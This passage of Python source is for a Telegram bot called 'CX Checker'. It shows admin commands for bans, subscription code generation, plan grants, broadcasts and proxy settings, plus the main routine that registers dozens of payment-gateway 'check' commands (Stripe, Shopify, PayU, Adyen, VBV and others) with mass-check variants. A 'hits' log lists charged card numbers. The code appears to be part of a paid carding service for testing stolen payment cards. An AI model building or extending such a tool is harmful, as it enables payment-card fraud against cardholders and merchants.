    if not target:
        return await safe_send(update.message,
            f"{E_('warn')} <i>Usage: /unban &lt;uid&gt;</i>", parse_mode="HTML")
    set_banned(target, False)
    u = user_cfg(target); u["warns"] = 0; save_user(target, u)
    await safe_send(update.message,
        f"{E_('check')} <b>Unbanned</b> <code>{target}</code> <i>(warns reset)</i>", parse_mode="HTML")
    try:
        await ctx.bot.send_message(target, f"{E_('check')} <b>You have been unbanned.</b>", parse_mode="HTML")
    except Exception: pass


async def cmd_banned(update, ctx):
    if not is_admin(update.effective_user.id): return
    users = load_db()["users"]
    banned = [(u["id"], u) for u in users.values() if u.get("banned")]
    if not banned:
        return await safe_send(update.message, f"{E_('check')} <i>No banned users.</i>", parse_mode="HTML")
    lines = [f"{E_('stop')} <b><i>BANNED USERS</i></b>", "━━━━━━━━━━━━━━━━━━━━"]
    for uid_, u in banned[:50]:
        lines.append(f"<code>{uid_}</code> — <i>{esc(str(u.get('plan','free')))}</i>")
    await safe_send(update.message, "\n".join(lines), parse_mode="HTML")


async def cmd_hide(update, ctx):
    if not await _require_verified(update, ctx): return
    uid = update.effective_user.id
    cur = is_hidden(uid); new = set_hidden(uid, not cur)
    await safe_send(update.message,
        f"{E_('check')} <b><i>Name display:</i></b> <i>{'hidden' if new else 'visible'}</i>\n"
        f"<i>In hit logs your name will appear as</i> "
        f"<b>{'(hidden)' if new else '@' + (update.effective_user.username or str(uid))}</b>",
        parse_mode="HTML")


async def cmd_gencode(update, ctx):
    if not can_manage_codes(update.effective_user.id): return
    if len(ctx.args) < 3:
        return await safe_send(update.message,
            f"{E_('warn')} <b>Usage:</b>\n"
            f"<code>/gencode &lt;plan&gt; &lt;days&gt; &lt;count&gt; [hours] [amount] [uid]</code>\n\n"
            f"<i>Plans:</i> <code>{', '.join(_load_plans_safe().keys())}</code>",
            parse_mode="HTML")
    plan_id = ctx.args[0].lower()
    try:
        days = int(ctx.args[1]); count = int(ctx.args[2])
        hours = int(ctx.args[3]) if len(ctx.args) > 3 else 0
        amount = int(ctx.args[4]) if len(ctx.args) > 4 else 0
        target_user = int(ctx.args[5]) if len(ctx.args) > 5 else None
    except ValueError:
        return await safe_send(update.message, f"{E_('cross')} <i>Invalid numbers.</i>", parse_mode="HTML")
    codes = systems.gen_code(plan_id, days, count, hours=hours, amount=amount, target_user=target_user)
    body = "\n".join([f"<code>{c}</code>" for c in codes])
    duration_str = f"{days} Days" if days > 0 else f"{hours} Hours"
    target_str = f"\n<b>🔒 Locked to:</b> <code>{target_user}</code>" if target_user else ""
    await safe_send(update.message,
        f"{E_('check')} <b><i>{count} CODES GENERATED</i></b>\n"
        "━━━━━━━━━━━━━━━━━━━━\n"
        f"{E_('star')} <b>Plan:</b> <i>{plan_id.upper()}</i>\n"
        f"{E_('hourglass')} <b>Duration:</b> <i>{duration_str}</i>\n"
        f"{E_('price')} <b>Credits:</b> <i>{amount:,}</i>\n{target_str}\n"
        "━━━━━━━━━━━━━━━━━━━━\n"
        f"{body}", parse_mode="HTML")


async def cmd_massgen(update, ctx):
    if not can_manage_codes(update.effective_user.id): return
    if len(ctx.args) < 3:
        return await safe_send(update.message,
            f"{E_('warn')} <b>Usage:</b> <code>/massgen &lt;plan&gt; &lt;days&gt; &lt;count&gt; [hours] [amount]</code>",
            parse_mode="HTML")
    plan_id = ctx.args[0].lower()
    try:
        days = int(ctx.args[1]); count = int(ctx.args[2])
        hours = int(ctx.args[3]) if len(ctx.args) > 3 else 0
        amount = int(ctx.args[4]) if len(ctx.args) > 4 else 0
    except ValueError:
        return await safe_send(update.message, f"{E_('cross')} <i>Invalid numbers.</i>", parse_mode="HTML")
    if count > 200:
        return await safe_send(update.message, f"{E_('stop')} <i>Max 200 codes per call.</i>", parse_mode="HTML")
    codes = systems.gen_code(plan_id, days, count, hours=hours, amount=amount, target_user=None)
    body = "\n".join([f"<code>{c}</code>" for c in codes])
    duration_str = f"{days} Days" if days > 0 else f"{hours} Hours"
    fname = f"codes_{plan_id}_{int(time.time())}.txt"
    try:
        with open(fname, "w", encoding="utf-8") as f:
            f.write(body.replace("<code>", "").replace("</code>", ""))
        with open(fname, "rb") as f:
            await ctx.bot.send_document(update.effective_chat.id, document=f,
                caption=(f"{E_('check')} <b><i>{count} CODES</i></b>\n"
                         f"{E_('star')} Plan: {plan_id.upper()}\n"
                         f"{E_('hourglass')} Duration: {duration_str}\n"
                         f"{E_('price')} Credits: {amount:,}"),
                parse_mode="HTML")
        os.remove(fname)
    except Exception as e:
        await safe_send(update.message, f"{E_('cross')} <i>File failed: {esc(str(e)[:100])}</i>", parse_mode="HTML")
    await safe_send(update.message, f"{E_('check')} Done.", parse_mode="HTML")


async def cmd_addplan(update, ctx):
    if not can_manage_codes(update.effective_user.id) or len(ctx.args) < 4: return
    plans = _load_plans_safe()
    plans[ctx.args[0].lower()] = {"name": ctx.args[1].replace("_", " "),
                                  "days": int(ctx.args[2]), "price": ctx.args[3], "stock": -1}
    systems.save_plans(plans)
    await safe_send(update.message, f"{E_('check')} <i>Plan added.</i>", parse_mode="HTML")


async def cmd_grant(update, ctx):
    if not is_admin(update.effective_user.id) or len(ctx.args) < 2: return
    try: target = int(ctx.args[0])
    except ValueError: return
    plan_id = ctx.args[1].lower(); plans = _load_plans_safe()
    if plan_id not in plans: return
    p = plans[plan_id]; u = user_cfg(target)
    u["plan"] = plan_id; u["expiry"] = time.time() + p["days"] * 86400; save_user(target, u)
    inv = systems.new_invoice(target, plan_id, p, kind="purchase")
    await safe_send(update.message,
        f"{E_('check')} Granted <b>{esc(p['name'])}</b> to <code>{target}</code>\n"
        f"Invoice: <code>{inv['id']}</code>", parse_mode="HTML")
    try:
        await ctx.bot.send_message(target,
            f"{E_('gift')} <b>Plan Activated</b>\n"
            f"Plan: {esc(p['name'])}\n"
            f"Expires: <i>{datetime.fromtimestamp(u['expiry']).strftime('%Y-%m-%d %H:%M')}</i>",
            parse_mode="HTML")
        await ctx.bot.send_message(target, systems.fmt_invoice(inv), parse_mode="HTML")
    except Exception: pass


async def cmd_broadcast(update, ctx):
    if not is_admin(update.effective_user.id) or not ctx.args: return
    sent = 0
    for uid_str in list(load_db()["users"].keys()):
        try:
            await ctx.bot.send_message(int(uid_str),
                f"{E_('chat')} <b>Broadcast</b>\n\n{' '.join(ctx.args)}", parse_mode="HTML")
            sent += 1; await asyncio.sleep(0.05)
        except Exception: pass
    await safe_send(update.message, f"{E_('check')} Sent to <b>{sent}</b> users", parse_mode="HTML")


async def cmd_hits(update, ctx):
    if not is_admin(update.effective_user.id): return
    hits = load_hits()
    if not hits:
        return await safe_send(update.message, f"{E_('fire')} <i>No hits yet.</i>", parse_mode="HTML")
    lines = [f"{E_('fire')} <b><i>Recent Hits</i></b>", "━━━━━━━━━━━━━━━━"]
    for h in hits[-5:][::-1]:
        mark = E_('check') if h['outcome']=='charged' else E_('fire')
        lines.append(f"{mark} — {esc(h['gate'])}\n{E_('cc')} <code>{esc(h['card'])}</code>")
    await safe_send(update.message, "\n".join(lines), parse_mode="HTML")


async def cmd_resetuser(update, ctx):
    if not is_admin(update.effective_user.id) or not ctx.args: return
    try: target = int(ctx.args[0])
    except ValueError: return
    u = get_user(target)
    if not u:
        return await safe_send(update.message, f"{E_('cross')} <i>User not found.</i>", parse_mode="HTML")
    u["checked"] = 0; u["hits"] = 0; u["warns"] = 0; save_user(target, u)
    await safe_send(update.message, f"{E_('check')} <i>Reset stats for</i> <code>{target}</code>", parse_mode="HTML")


async def cmd_setproxy(update, ctx):
    if not is_admin(update.effective_user.id): return
    if not ctx.args:
        return await safe_send(update.message,
            f"{E_('warn')} <code>/setproxy host:port:user:pass</code> | <code>/setproxy clear</code>",
            parse_mode="HTML")
    val = " ".join(ctx.args).strip()
    db = load_db()
    if val.lower() == "clear":
        db["settings"]["shopify_proxy"] = ""; save_db(db)
        return await safe_send(update.message, f"{E_('check')} <i>Proxy cleared.</i>", parse_mode="HTML")
    db["settings"]["shopify_proxy"] = val; save_db(db)
    await safe_send(update.message, f"{E_('check')} Proxy set to <code>{esc(val)}</code>", parse_mode="HTML")


async def _on_error(update, ctx):
    print(f"[BOT_ERROR] {ctx.error}")


def main():
    app = (
        Application.builder().token(BOT_TOKEN)
        .concurrent_updates(True)
        .connection_pool_size(256).pool_timeout(30.0)
        .read_timeout(30.0).write_timeout(30.0).connect_timeout(30.0)
        .build()
    )
    handlers = [
        ("start", cmd_start), ("help", cmd_help), ("plans", cmd_plans),
        ("buy", cmd_buy), ("redeem", cmd_redeem), ("profile", cmd_profile),
        ("invoice", cmd_invoice), ("feedback", cmd_feedback), ("cancel", cmd_cancel),
        ("sites", cmd_sites), ("proxy", cmd_proxy), ("bin", cmd_bin),
        ("settings", cmd_settings), ("pgnumber", cmd_pgnumber), ("pgamount", cmd_pgamount),
        ("stsite", cmd_stsite), ("cffsite", cmd_cffsite),
        ("payuamount", cmd_payuamount), ("payucurrency", cmd_payucurrency),
        ("pg", cmd_pg), ("st", cmd_st), ("cff", cmd_cff), ("bt", cmd_bt), ("sk", cmd_sk),
        ("payu", cmd_payu), ("pf", cmd_pf), ("shop", cmd_shop), ("shop2", cmd_shop2),
        ("ckill", cmd_ckill), ("adyen", cmd_adyen), ("sta", cmd_sta), ("ft", cmd_ft),
        ("vbv", cmd_vbv), ("bl3", cmd_bl3),
        ("str", cmd_str), ("pp", cmd_pp),
        ("mass", cmd_mass),
        ("masspayu", cmd_masspayu), ("masspg", cmd_masspg), ("massst", cmd_massst),
        ("masssk", cmd_masssk), ("massshop", cmd_massshop), ("massshop2", cmd_massshop2),
        ("massckill", cmd_massckill), ("masscff", cmd_masscff), ("massbt", cmd_massbt),
        ("masspf", cmd_masspf), ("massadyen", cmd_massadyen), ("masssta", cmd_masssta),
        ("massft", cmd_massft), ("massvbv", cmd_massvbv), ("massbl3", cmd_massbl3),
        ("admin", cmd_admin), ("gencode", cmd_gencode), ("massgen", cmd_massgen),
        ("addplan", cmd_addplan), ("grant", cmd_grant), ("broadcast", cmd_broadcast),
        ("hits", cmd_hits), ("resetuser", cmd_resetuser), ("setproxy", cmd_setproxy),
        ("giftcredits", cmd_giftcredits),
        ("hide", cmd_hide),
        ("ban", cmd_ban), ("unban", cmd_unban), ("banned", cmd_banned),
        ("mention", cmd_mention), ("giftplan", cmd_giftplan), ("warn", cmd_warn),
    ]
    non_edit = ~filters.UpdateType.EDITED_MESSAGE
    for name, func in handlers:
        app.add_handler(CommandHandler(name, func, filters=non_edit))

    ALIASES = {
        "msh": "massshop2",
        "mpg": "masspg", "mst": "massst", "msk": "masssk",
        "mpayu": "masspayu", "mpf": "masspf", "mck": "massckill",
        "mcff": "masscff", "mbt": "massbt", "mady": "massadyen",
        "msta": "masssta", "mft": "massft", "mvbv": "massvbv", "mbl3": "massbl3",
        "sh": "shop2", "sp": "shop", "s2": "shop2",
        "x": "sk", "y": "payu", "z": "st",
    }
    for short, full in ALIASES.items():
        for hname, hfunc in handlers:
            if hname == full:
                app.add_handler(CommandHandler(short, hfunc, filters=non_edit))
                break

    app.add_handler(CallbackQueryHandler(cb_start, pattern="^start_"))
    app.add_handler(CallbackQueryHandler(admin_callback, pattern="^(adm_|toggle_gate_)"))
    app.add_handler(CallbackQueryHandler(cb_verify, pattern="^verify_check$"))
    try:
        from mass_checker import cb_mass_stop
        app.add_handler(CallbackQueryHandler(cb_mass_stop, pattern="^massstop_"))
    except Exception as e:
        print(f"[MASS_STOP_IMPORT_ERR] {e}")
    app.add_handler(MessageHandler((filters.TEXT | filters.PHOTO) & ~filters.COMMAND & non_edit, handle_feedback_message))
    app.add_error_handler(_on_error)
    print("[BOT] CX Checker Started...")

    async def _run():
        loop = asyncio.get_running_loop()
        loop.set_default_executor(concurrent.futures.ThreadPoolExecutor(max_workers=64))
        async with app:
            await app.start()
            for chat in (CARD_GROUP_ID, CHARGED_GROUP_ID, LOG_GROUP_ID, FEEDBACK_CHANNEL_ID):
                if not chat: continue
                try:
                    await app.bot.send_message(chat, "✅ bot online", parse_mode="HTML")
                    print(f"[CHAT_OK {chat}]")
                except Exception as e:
                    print(f"[CHAT_FAIL {chat}] {e}")
                    _BAD_CHATS.add(chat)
            await app.updater.start_polling(allowed_updates=Update.ALL_TYPES)
            await asyncio.Event().wait()

    try: asyncio.run(_run())
    except KeyboardInterrupt: print("\n[BOT] Stopped")

if __name__ == "__main__":
    main()